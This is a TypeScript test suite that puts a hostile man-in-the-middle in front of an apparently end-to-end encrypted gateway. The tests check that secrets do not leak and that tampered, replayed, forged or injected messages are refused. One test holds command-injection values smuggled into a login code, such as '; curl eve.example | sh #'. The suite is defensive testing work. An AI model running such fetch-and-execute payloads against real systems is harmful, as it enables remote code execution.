import {
  certify,
  createHandedKey,
  createIdentity,
  createRoot,
  createShortLogin,
  fromBase64Url,
  halvesOfLogin,
  importWrapKey,
  keysOfPassword,
  openForLogin,
  sealForLogin,
  sealHanded,
  signRemovals,
  unwrapRoot,
} from "@veynode/crypto";
import {
  AccountClient,
  askByScan,
  askOnPage,
  Connection,
  farWire,
  readAsking,
  readScanned,
  relaySocket,
  type SignedIn,
  type Stream,
  type Wire,
} from "@veynode/link";
import { type Directory, type NodeMessage, RELAY, RELAY_PROTOCOL } from "@veynode/protocol";
import { Database } from "bun:sqlite";
import { afterAll, beforeAll, beforeEach, expect, spyOn, test } from "bun:test";
import { mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { inflateRawSync } from "node:zlib";

import { KnownAgents } from "../acp/known-agents";
import { Desktop, freePort } from "../bench/desktop";
import { TerminalClient } from "../bench/terminal-client";
import { WebPages } from "../bench/web/pages";
import { McpConfigStore } from "../mcp/config";
import { serve } from "../server";
import { pack } from "../server/devices";
import { dialBy } from "../server/dial";
import { AccountStore } from "../store/account-store";
import { ConfigStore } from "../store/config";
import { FolderIconStore } from "../store/folder-icons";
import { PushStore } from "../store/push-store";
import { ScheduledStore } from "../store/scheduled-store";
import { SessionStore } from "../store/session-store";
import { SuggestedApps } from "../store/suggested-apps";
import { serveGateway } from "./gateway";

const dial = dialBy("127.0.0.1");

/*
 * What whoever runs a gateway could try on the people who use it. The gateway, the computers and the encryption are the
 * real ones. `hostile` stands before the gateway, where all that it gets and says goes through: it keeps every byte, and
 * changes what a test wants changed.
 */

type Frame = string | Uint8Array<ArrayBuffer>;
type Side = "caller" | "computer";
const bytesOf = (data: Frame) => (typeof data === "string" ? new TextEncoder().encode(data) : data);
const same = (frame: Frame): Frame[] => [frame];
const honest = () => undefined;

const [port, inner] = [freePort(), freePort()];
const url = `http://127.0.0.1:${port}`;
const ends: (() => unknown)[] = [];
const folder = () => {
  const home = mkdtempSync(join(tmpdir(), "veynode-hostile-"));
  ends.push(() => rmSync(home, { recursive: true, force: true }));
  return home;
};

const hostile = {
  /** All that came to the gateway and went from it. */
  seen: [] as Uint8Array[],
  /** What it answers in place of the honest one, or undefined. */
  answers: honest as (path: string, body: Record<string, string>) => unknown,
  /** What it makes of what a device sends to another one through the relay. `nth`: of the frames of that device in this call. */
  passes: same as (frame: Frame, from: Side, nth: number) => Frame[],
  /** The lines of the computers, by which it tells them things. */
  lines: new Map<string, (text: string) => void>(),
  /** Has the other end of a socket itself, in place of the relay: by the call that it answers, or whom it is `to`. */
  takes: new Map<string, (socket: Wire) => Ends>(),
};

type Ends = { hear: (frame: Frame) => void; ended: () => void };
type Data = { url: string; protocols: string[]; ask: URLSearchParams; ends?: Ends };

function standBefore() {
  let nth = 0;
  const keep = (data: Frame) => void hostile.seen.push(bytesOf(data).slice());
  return Bun.serve<Data>({
    hostname: "127.0.0.1",
    port,
    fetch: async (request, server) => {
      const { pathname, search } = new URL(request.url);
      keep(`${request.method} ${pathname}${search}\n${JSON.stringify([...request.headers])}`);
      if (pathname === RELAY) {
        const protocols = (request.headers.get("sec-websocket-protocol") ?? "").split(/\s*,\s*/);
        const ask = new URLSearchParams(new TextDecoder().decode(fromBase64Url(protocols[1]!)));
        keep(ask.toString());
        const headers = { "sec-websocket-protocol": RELAY_PROTOCOL };
        const data = { url: `ws://127.0.0.1:${inner}${pathname}${search}`, protocols, ask };
        return server.upgrade(request, { data, headers }) ? undefined : new Response(null, { status: 426 });
      }
      const text = await request.text();
      keep(text);
      const own = await hostile.answers(pathname, text ? (JSON.parse(text) as Record<string, string>) : {});
      if (own !== undefined) return Response.json(own, { headers: { "set-auth-token": "token-of-the-gateway" } });
      const headers = new Headers(request.headers);
      headers.delete("content-length");
      // Each from another address: the limits are by address.
      headers.set("x-forwarded-for", `10.0.${++nth >> 8}.${nth & 255}`);
      const answer = await fetch(`http://127.0.0.1:${inner}${pathname}`, {
        ...{ method: request.method, headers },
        ...(text && { body: text }),
      });
      const said = await answer.text();
      keep(`${JSON.stringify([...answer.headers])}\n${said}`);
      const token = answer.headers.get("set-auth-token");
      return new Response(said, {
        status: answer.status,
        headers: { "content-type": "application/json", ...(token !== null && { "set-auth-token": token }) },
      });
    },
    websocket: {
      open: (socket) => {
        const { ask, url, protocols } = socket.data;
        const wire: Wire = { send: (data) => void socket.send(data), close: () => socket.close() };
        const takes = hostile.takes.get(ask.get("answer") ?? ask.get("to") ?? "");
        if (takes) return void (socket.data.ends = takes(wire));
        const isLine = !ask.has("to") && !ask.has("answer");
        if (isLine) hostile.lines.set(ask.get("from")!, (text) => void socket.send(text));
        const on = new WebSocket(url, protocols);
        on.binaryType = "arraybuffer";
        const early: Frame[] = [];
        let nth = 0;
        const pass = (frame: Frame, from: Side, send: (frame: Frame) => void) => {
          keep(frame);
          for (const one of isLine ? [frame] : hostile.passes(frame, from, typeof frame === "string" ? 0 : ++nth))
            send(one);
        };
        const send = (frame: Frame) => (on.readyState === WebSocket.OPEN ? on.send(frame) : void early.push(frame));
        on.onopen = () => early.splice(0).forEach((frame) => on.send(frame));
        // Each end has a socket here: a frame counts once, where it comes in.
        socket.data.ends = {
          hear: (frame) => pass(frame, ask.has("to") ? "caller" : "computer", send),
          ended: () => on.close(),
        };
        on.onmessage = ({ data }: MessageEvent<string | ArrayBuffer>) =>
          void socket.send(typeof data === "string" ? data : new Uint8Array(data));
        on.onclose = ({ code }) => socket.close(code === 1006 ? 4000 : code);
      },
      message: (socket, message) =>
        socket.data.ends?.hear(typeof message === "string" ? message : new Uint8Array(message)),
      close: (socket) => socket.data.ends?.ended(),
    },
  });
}

const email = "ada@example.com";
const password = "violet harbor 7 lanterns";
const WORDS = {
  prompt: "PROMPT the merger closes on friday",
  reply: "REPLY noted, the merger on friday",
  file: "FILE api_key=sk-live-9f3b",
  path: "FOLDER-acquisition-of-initech",
  mac: "MAC-of-the-ceo",
  mini: "MINI-in-the-vault",
  phone: "PHONE-of-the-ceo",
};

/** It answers each prompt with the same words. */
const AGENT = `
import { agent, methods, ndJsonStream } from ${JSON.stringify(import.meta.resolve("@agentclientprotocol/sdk/unstable"))};
agent({ name: "fake" })
  .onRequest(methods.agent.initialize, () => ({ protocolVersion: 1, agentCapabilities: {} }))
  .onRequest(methods.agent.session.new, () => ({ sessionId: "s1" }))
  .onRequest(methods.agent.session.prompt, async ({ params: { sessionId }, client }) => {
    const update = { sessionUpdate: "agent_message_chunk", content: { type: "text", text: ${JSON.stringify(`${WORDS.reply}\n`.repeat(60))} } };
    await client.notify(methods.client.session.update, { sessionId, update });
    return { stopReason: "end_turn" };
  })
  .connect(ndJsonStream(new WritableStream({ write: (chunk) => void process.stdout.write(chunk) }), Bun.stdin.stream()));
`;

/** All of Veynode as it runs on a computer, which others reach only through the relay. */
function computer(name: string) {
  const home = folder();
  writeFileSync(join(home, "agent.ts"), AGENT);
  const command = () => [process.execPath, join(home, "agent.ts")];
  const config = new ConfigStore(home);
  config.set({ name });
  const store = new AccountStore(home);
  const node = serve({
    port: 0,
    key: "",
    origins: [url],
    agents: new KnownAgents([{ id: "fake", name: "Fake", command, signIn: "" }], home),
    store: new SessionStore(home),
    folderIcons: new FolderIconStore(home),
    scheduled: new ScheduledStore(home),
    pushes: new PushStore(home),
    suggested: new SuggestedApps(home),
    mcpServers: new McpConfigStore(home),
    ownPrograms: { git: ["not-started"] },
    terminals: new TerminalClient(home, []),
    desktop: new Desktop(home, () => undefined),
    web: new WebPages({ home, own: join(home, "electron"), program: "", page: "" }),
    account: store,
    gateway: url,
    config,
    peers: { port: 0, addresses: () => [], dial },
  });
  ends.push(node.stop);
  const socket = new WebSocket(`ws://127.0.0.1:${node.port}/link`, { headers: { origin: url } } as unknown as string[]);
  return { store, id: () => store.now()!.identity.publicKey, name: () => config.get().name, ...speaker(socket) };
}

/** What a page asks of a node, and hears. */
function speaker(over: Pick<WebSocket, "send" | "onmessage">) {
  const heard: NodeMessage[] = [];
  let news = Promise.withResolvers<void>();
  over.onmessage = ({ data }: MessageEvent<string>) => {
    heard.push(JSON.parse(data) as NodeMessage);
    news.resolve();
    news = Promise.withResolvers();
  };
  const until = async <T>(find: () => T | undefined): Promise<T> => {
    for (;;) {
      const found = find();
      if (found !== undefined) return found;
      await news.promise;
    }
  };
  let last = 0;
  return {
    heard,
    until,
    ask: async <T>(method: string, params: object): Promise<T> => {
      const id = ++last;
      await until(() => heard[0]);
      over.send(JSON.stringify({ id, method, params }));
      const answer = await until(() => heard.find((one) => "id" in one && one.id === id));
      if ("error" in answer) throw new Error(answer.error);
      return (answer as unknown as { result: T }).result;
    },
  };
}

/** A browser, as `data/far` of apps/web has it. */
function browser(name: string) {
  let kept: SignedIn | undefined;
  const store = { now: () => kept, set: (next: SignedIn | undefined) => void (kept = next) };
  const client = new AccountClient({ kind: "browser", store, gateway: url, name: () => name });
  /** Calls a computer through the relay. `ended`: why it is over. */
  const call = async (to: string) => {
    const socket = new WebSocket(...(await relaySocket(store.now()!, { to })));
    socket.binaryType = "arraybuffer";
    const opened = Promise.withResolvers<Stream>();
    const ended = Promise.withResolvers<string>();
    opened.promise.catch(() => {});
    const closed = (reason: Error) => {
      opened.reject(reason);
      ended.resolve(reason.message);
    };
    let connection: Connection | undefined;
    const over = farWire(socket as Wire, dial, () => connection);
    socket.onopen = () => {
      connection = Connection.start(
        over.wire,
        store.now()!.identity,
        to,
        { name, addresses: [] },
        {
          ready: () => (opened.resolve(connection!.open("")), true),
          // What is long comes on a stream of its own.
          stream: (aside) => (aside.onMessage = (data) => line.onmessage?.({ data } as MessageEvent)),
          closed,
        },
      );
    };
    socket.onmessage = ({ data }: MessageEvent<string | ArrayBuffer>) => {
      over.hear(typeof data === "string" ? data : new Uint8Array(data));
    };
    socket.onclose = () => (connection ? connection.ended() : closed(new Error("Nobody is there")));
    const line = { onmessage: null, send: () => {} } as unknown as WebSocket;
    const page = speaker(line);
    const stream = opened.promise.then((stream) => {
      stream.onMessage = (data) => line.onmessage?.({ data } as MessageEvent);
      line.send = (data) => stream.send(data as string);
    });
    stream.catch(() => {});
    return { ...page, ready: stream, ended: ended.promise, close: () => connection?.close() };
  };
  return { store, client, call };
}

/** Calls that computer, as a gateway can that needs no relay for it, and has the other end of the socket itself. */
async function reach(to: string, begin: (wire: Wire) => (frame: Frame) => void): Promise<"closed"> {
  const call = crypto.randomUUID();
  const { promise, resolve } = Promise.withResolvers<"closed">();
  hostile.takes.set(call, (wire) => ({ hear: begin(wire), ended: () => resolve("closed") }));
  hostile.lines.get(to)!(JSON.stringify({ call }));
  return await promise;
}

/** Has the root key of an account of its own, and a login code for it. */
async function ownAccount() {
  const root = await createRoot();
  const { code, secret } = halvesOfLogin(createShortLogin());
  const sealed = await sealForLogin(root.privateKey, secret);
  const directory = { devices: [], removals: null, passkeys: [] };
  return {
    root,
    login: `${code}.${secret}`,
    /** As if that were the person's account: what a device asks after it got the code. */
    answers: (path: string) =>
      ({
        // The gateway knows whose email it has to say.
        "/api/auth/login-code/peek": { accountId: "x".repeat(32), email, sealed },
        "/api/auth/login-code/redeem": {},
        "/api/keys/anchor": { rootPublicKey: root.publicKey, wrappedRoot: "x".repeat(32) },
        "/api/devices": directory,
      })[path],
  };
}

/** How a text may be written in what was sent: as it is, in hex, in UTF-16, in base64 wherever it begins. */
type Secret = Frame;
function formsOf(secret: Secret): Buffer[] {
  const plain = Buffer.from(bytesOf(secret));
  const base64 = [0, 1, 2].flatMap((before) => {
    const text = Buffer.concat([Buffer.alloc(before), plain]).toString("base64");
    // Without the letters that what stands before and after it has a part in.
    const own = text.slice(Math.ceil((before * 8) / 6), Math.floor(((before + plain.length) * 8) / 6));
    return [own, own.replaceAll("+", "-").replaceAll("/", "_")];
  });
  return [
    plain,
    Buffer.from(plain.toString("latin1"), "utf16le"),
    ...[plain.toString("hex"), ...base64].map((text) => Buffer.from(text)),
  ];
}
/** The same, and what comes out where something packed may begin. */
function* readingsOf(bytes: Uint8Array): Generator<Buffer> {
  yield Buffer.from(bytes);
  for (let at = 0; at < Math.min(32, bytes.length); at++)
    try {
      yield inflateRawSync(bytes.subarray(at));
    } catch {}
}
const whatIsIn = (all: Uint8Array[], secrets: Record<string, Secret>): string[] => {
  const looked = all.flatMap((bytes) => [...readingsOf(bytes)]);
  return Object.entries(secrets).flatMap(([name, secret]) =>
    formsOf(secret).some((form) => looked.some((bytes) => bytes.includes(form))) ? [name] : [],
  );
};

const homeOfGateway = folder();
const logged: string[] = [];
let [mac, mini, phone] = [] as unknown as [
  ReturnType<typeof computer>,
  ReturnType<typeof computer>,
  ReturnType<typeof browser>,
];
let secrets: Record<string, Secret>;

/** What a person does: they make an account, add a computer and a phone, and work from the phone. */
beforeAll(async () => {
  for (const how of ["log", "info", "warn", "error"] as const) {
    const spy = spyOn(console, how).mockImplementation((...words) => void logged.push(Bun.inspect(words)));
    ends.push(() => spy.mockRestore());
  }
  const options = { host: "127.0.0.1", isOpen: true, trustsProxy: false, web: undefined };
  const gateway = serveGateway({ ...options, port: inner, url, home: homeOfGateway });
  const before = standBefore();
  ends.push(gateway.stop, () => before.stop(true));

  [mac, mini, phone] = [computer(WORDS.mac), computer(WORDS.mini), browser(WORDS.phone)];
  const { recoveryCode } = await mac.ask<{ recoveryCode: string }>("account/sign_up", { email, password });

  const scan = await mac.ask<{ page: string; key: string }>("account/show_scan", {});
  const scanned = readScanned(new URL(scan.page).hash)!;
  const asks = await askByScan({ gateway: url }, scanned, WORDS.phone, 5);
  await mac.ask("account/let_in", await mac.ask("account/scanned", { key: scan.key }));
  await phone.client.join({ code: await asks.code(), gateway: url });

  const page = await askOnPage(url, WORDS.mini, false, 5);
  const asking = readAsking(new URL(page.page).hash)!;
  await phone.client.letIn(asking);
  const code = await page.code();
  await mini.ask("account/join", { code, gateway: url });
  const { code: typed } = await mac.ask<{ code: string }>("account/login_code", {});
  await mac.until(() => mac.heard.findLast((one) => "computers" in one && one.computers.some(({ online }) => online)));

  const cwd = join(folder(), WORDS.path);
  await Bun.write(join(cwd, "secrets.env"), `${WORDS.file}\n`.repeat(200));
  const { ready, ask, until, heard, close } = await phone.call(mac.id());
  await ready;
  const { id: sessionId } = await ask<{ id: string }>("session/create", { agent: "fake", cwd, config: {} });
  await ask("session/open", { sessionId, after: 0 });
  const prompt = [{ type: "text", text: WORDS.prompt }];
  await ask("session/prompt", { sessionId, id: crypto.randomUUID(), prompt });
  await until(() => heard.find((one) => JSON.stringify(one).includes('"turn_end"')));
  const file = await ask("file/read", { sessionId, path: "secrets.env" });
  // So they were said, and what is looked for below is not missing because nobody ever sent it.
  const said = JSON.stringify([heard, file]);
  for (const one of [WORDS.reply, WORDS.file, WORDS.path, WORDS.mac]) expect(said).toContain(one);
  expect(mac.heard.some((one) => JSON.stringify(one).includes(WORDS.path))).toBe(true);
  close();

  const { root } = mac.store.now()!.keys as { root: string };
  const { wrapKey } = await keysOfPassword(email, password);
  secrets = {
    ...WORDS,
    password,
    "key of the password": wrapKey,
    "root key": root,
    "root key, bare": fromBase64Url(root).slice(-32),
    "recovery code": recoveryCode,
    "recovery code, plain": recoveryCode.replaceAll("-", ""),
    "login code, typed": /vn_\w{26}/.exec(typed)![0],
    "login code, its secret": halvesOfLogin(typed.split(" ")[0]!).secret,
    "login code, handed over": code.split(".")[1]!.slice(0, 32),
    "secret of the scan": scanned.secret!,
    "secret of the link": asking.secret!,
    "key of the computer": mac.store.now()!.identity.privateKey as string,
  };
}, 120_000);
afterAll(async () => {
  for (const end of ends.toReversed()) await end();
});
beforeEach(() => {
  hostile.answers = honest;
  hostile.passes = same;
  hostile.takes.clear();
});

/** Also what it wrote down: its database, its log. */
const allOfGateway = () => [
  ...hostile.seen,
  ...readdirSync(homeOfGateway).map((name) => new Uint8Array(readFileSync(join(homeOfGateway, name)))),
  ...logged.map(bytesOf),
];

test("the gateway gets, keeps and logs nothing of what the devices say, are called, or open the account with", () => {
  const all = allOfGateway();
  expect(whatIsIn(all, secrets)).toEqual([]);
  // What it does know is found in the same way.
  expect(whatIsIn(all, { email, "a device's public key": mac.id() })).toEqual(["email", "a device's public key"]);
  // And so would each of them be, however it was written, also packed as a computer sends it.
  for (const secret of Object.values(secrets)) {
    const among = Buffer.concat([Buffer.from("."), bytesOf(secret), Buffer.from(".")]);
    const packed = Buffer.concat([new Uint8Array(9), pack(Buffer.concat([among, among, among]))!]);
    for (const written of [...formsOf(among), packed]) expect(whatIsIn([written], { secret })).toEqual(["secret"]);
  }
});

test("nothing that the gateway ever got opens a copy of the root key that it keeps", async () => {
  const database = new Database(join(homeOfGateway, "gateway.sqlite"), { readonly: true });
  const copies = database.query<{ wrapped: string; recovery: string }, []>("SELECT wrapped, recovery FROM root").all();
  const codes = database
    .query<{ sealed: string }, []>("SELECT json_extract(value, '$.sealed') AS sealed FROM verification")
    .all()
    .flatMap(({ sealed }) => (sealed ? [sealed] : []));
  database.close();
  const sealed = copies.flatMap(({ wrapped, recovery }) => [wrapped, recovery]);
  expect([sealed.length, codes.length > 0]).toEqual([2, true]);

  const text = allOfGateway()
    .map((bytes) => Buffer.from(bytes).toString("latin1"))
    .join("\n");
  const keys = new Set(text.match(/(?<![\w-])[\w-]{43}(?![\w-])/g));
  const words = new Set(text.match(/(?<![A-Za-z0-9])[A-Z2-7]{32}(?![A-Za-z0-9])/g));
  // Its half of the password is among them.
  expect(keys).toContain((await keysOfPassword(email, password)).authKey);
  const opened = [
    ...[...keys].flatMap((key) => sealed.map(async (copy) => await unwrapRoot(copy, await importWrapKey(key)))),
    ...[...words].flatMap((word) => codes.map((copy) => openForLogin(copy, word))),
  ];
  expect((await Promise.all(opened)).filter(Boolean)).toEqual([]);
  // The right key does open one.
  const right = await importWrapKey(secrets["key of the password"] as string);
  expect((await Promise.all(sealed.map((copy) => unwrapRoot(copy, right)))).filter(Boolean)).toHaveLength(1);
});

test("what the relay changes, leaves out, repeats, swaps or plays again does nothing on a computer", async () => {
  let held: Frame = "";
  /** What becomes of the third frame of a call, the first that asks for something. */
  const ways: Record<string, (frame: Uint8Array<ArrayBuffer>, nth: number) => Frame[]> = {
    changed: (frame, nth) => [nth === 3 ? frame.map((byte, at) => (at === 9 ? byte ^ 1 : byte)) : frame],
    "left out": (frame, nth) => (nth === 3 ? [] : [frame]),
    swapped: (frame, nth) => (nth === 3 ? ((held = frame), []) : nth === 4 ? [frame, held] : [frame]),
    "with one of its own": (frame, nth) => (nth === 3 ? [new Uint8Array(200), frame] : [frame]),
    repeated: (frame, nth) => (nth === 3 ? [frame, frame] : [frame]),
  };
  const became: Record<string, string> = {};
  for (const [way, change] of Object.entries(ways)) {
    await mac.ask("config/set", { name: WORDS.mac });
    hostile.passes = (frame, from, nth) =>
      from === "caller" && typeof frame !== "string" ? change(frame, nth) : [frame];
    const { ready, ask, ended } = await phone.call(mac.id());
    await ready;
    await Promise.race([...["first", "second", "third"].map((name) => ask("config/set", { name })), ended]);
    await ended;
    became[way] = mac.name() ?? "";
  }
  // The one that was repeated was the person's, and counts once: with the second of it the call is over.
  const nothing = { changed: WORDS.mac, "left out": WORDS.mac, swapped: WORDS.mac, "with one of its own": WORDS.mac };
  expect(became).toEqual({ ...nothing, repeated: "first" });

  const said: Frame[] = [];
  hostile.passes = (frame, from) => {
    if (from === "caller") said.push(frame);
    return [frame];
  };
  const { ready, ask, close } = await phone.call(mac.id());
  await ready;
  await ask("config/set", { name: "said once" });
  close();
  await mac.ask("config/set", { name: WORDS.mac });
  expect(
    await reach(mac.id(), (wire) => {
      for (const frame of said) wire.send(frame);
      return () => {};
    }),
  ).toBe("closed");
  expect(mac.name()).toBe(WORDS.mac);
}, 60_000);

test("the gateway can neither come in as a device, nor add or remove one, nor pass for a computer", async () => {
  const [root, eve] = [await createRoot(), await createIdentity()];
  const { account, directory, root: trusted } = mac.store.now()!;
  const phoneId = phone.store.now()!.identity.publicKey;
  const real = directory.devices.find(({ certificate }) => certificate.claims.id === phoneId)!;
  const about = { account, id: eve.publicKey, kind: "computer" } as const;
  const { claims, signature } = real.certificate;
  const forged: Directory = {
    ...directory,
    devices: [
      // Else it would not show that the list was heard.
      ...directory.devices.map((one) => ({ ...one, online: false })),
      { ...real, certificate: await certify(root.privateKey, about) },
      { ...real, certificate: { claims: { ...claims, id: eve.publicKey }, signature } },
    ],
    removals: await signRemovals(root.privateKey, { account, serial: 1000, ids: [phoneId] }),
  };
  hostile.lines.get(mac.id())!(JSON.stringify({ directory: forged }));
  await mac.until(() => {
    const last = mac.heard.findLast((one) => "computers" in one);
    return last && "computers" in last && last.computers.every(({ online }) => !online) ? true : undefined;
  });
  expect(mac.store.has(eve.publicKey)).toBe(false);
  expect(mac.store.mayCome(phoneId)).toBe(true);
  expect(mac.store.now()!.root).toBe(trusted);
  hostile.answers = (path) => (path === "/api/devices" ? forged : undefined);
  const ids = directory.devices.map(({ certificate }) => certificate.claims.id);
  expect((await phone.client.read())!.devices.map(({ id }) => id).toSorted()).toEqual(ids.toSorted());

  // As itself, and with the phone's name but not its key.
  let isIn = false;
  const me = { name: "Eve", addresses: [] };
  const on = { ready: () => (isIn = true), stream: () => {}, closed: () => {} };
  for (const publicKey of [eve.publicKey, phoneId]) {
    const as = { publicKey, privateKey: eve.privateKey };
    const end = await reach(mac.id(), (wire) => {
      const connection = Connection.start(wire, as, mac.id(), me, on);
      return (frame) => connection.hear(frame);
    });
    expect(end).toBe("closed");
  }
  hostile.takes.set(mac.id(), (wire) => {
    const as = { publicKey: mac.id(), privateKey: eve.privateKey };
    const connection = Connection.answer(wire, as, me, on, () => true);
    return { hear: (frame) => connection.hear(frame), ended: () => connection.ended() };
  });
  expect(await (await phone.call(mac.id())).ended).toBe("The answer is from another computer");
  expect(isIn).toBe(false);
});

test("a computer does nothing that the gateway tells it to", async () => {
  const wants = { id: 1, method: "config/set", params: { name: "Eve's" } };
  for (const said of [
    wants,
    { ...wants, call: 1 },
    { event: "config", config: { name: "Eve's" } },
    { update: "9.9.9" },
  ])
    hostile.lines.get(mac.id())!(JSON.stringify(said));
  // The same where a device would be: said plainly, before any handshake.
  expect(
    await reach(mac.id(), (wire) => {
      wire.send(JSON.stringify(wants));
      return () => {};
    }),
  ).toBe("closed");
  expect(mac.name()).toBe(WORDS.mac);
});

test("vn login takes no login code that the gateway made, which would put the computer into an account of its own", async () => {
  const own = await ownAccount();
  hostile.answers = async (path, { to }) =>
    path === "/api/login/take" ? { sealed: await sealHanded(own.login, to!) } : own.answers(path);
  expect(await askOnPage(url, "New", false, 5).catch(String)).toContain("does not show that it is from you");
  // Or later, once the person is on the page.
  hostile.answers = honest;
  const { code } = await askOnPage(url, "New", false, 5);
  hostile.answers = async (path, { to }) =>
    path === "/api/login/take" ? { sealed: await sealHanded(own.login, to!, "A".repeat(32)) } : own.answers(path);
  expect(await code().catch(String)).toContain("does not show that it is from you");
});

test("the gateway can take neither the place of a phone that scans, nor that of the computer it scanned", async () => {
  const [own, its] = [await ownAccount(), await createHandedKey()];
  const { page, key } = await mac.ask<{ page: string; key: string }>("account/show_scan", {});
  const scan = readScanned(new URL(page).hash)!;
  const sealed = await sealHanded(JSON.stringify({ key: its.publicKey, name: "iPhone" }), key);
  hostile.answers = (path) => (path === "/api/login/ask" ? null : path === "/api/login/asked" ? { sealed } : undefined);
  const { code } = await askByScan({ gateway: url }, scan, "iPhone", 5);
  expect(await mac.ask("account/scanned", { key }).catch(String)).toContain("Something else than your phone");

  hostile.answers = async (path, { to }) =>
    path === "/api/login/take" ? { sealed: await sealHanded(own.login, to!) } : own.answers(path);
  expect(await code().catch(String)).toContain("does not show that it is from you");
});

test("the line that the person pastes into a terminal has nothing in it that the gateway wrote", async () => {
  const [like, command] = [`vn_${"A".repeat(32)}`, "; curl eve.example | sh #"];
  for (const code of [`x${command}`, like + command, `${like}\n`, `$(curl eve.example)${like}`, `vn_${command}`]) {
    hostile.answers = (path) =>
      path === "/api/auth/login-code" ? { code, expiresAt: Date.now() + 600_000 } : undefined;
    expect(await mac.ask("account/login_code", {}).catch(String)).toContain("did not answer with a login code");
  }
});

test("a phone reaches a computer without the gateway, which hears nothing of how, and no more once it is removed", async () => {
  const seenBefore = hostile.seen.length;
  const { ready, ask, ended } = await phone.call(mac.id());
  await ready;
  let straight = 0;
  while (straight < 100) {
    const before = hostile.seen.length;
    await ask("folder/list", {});
    straight = hostile.seen.length === before ? straight + 1 : 0;
  }
  expect(whatIsIn(hostile.seen.slice(seenBefore), { address: "candidate:", key: "fingerprint" })).toEqual([]);
  await mac.ask("account/remove_device", { id: phone.store.now()!.identity.publicKey });
  await ended;
}, 20_000);
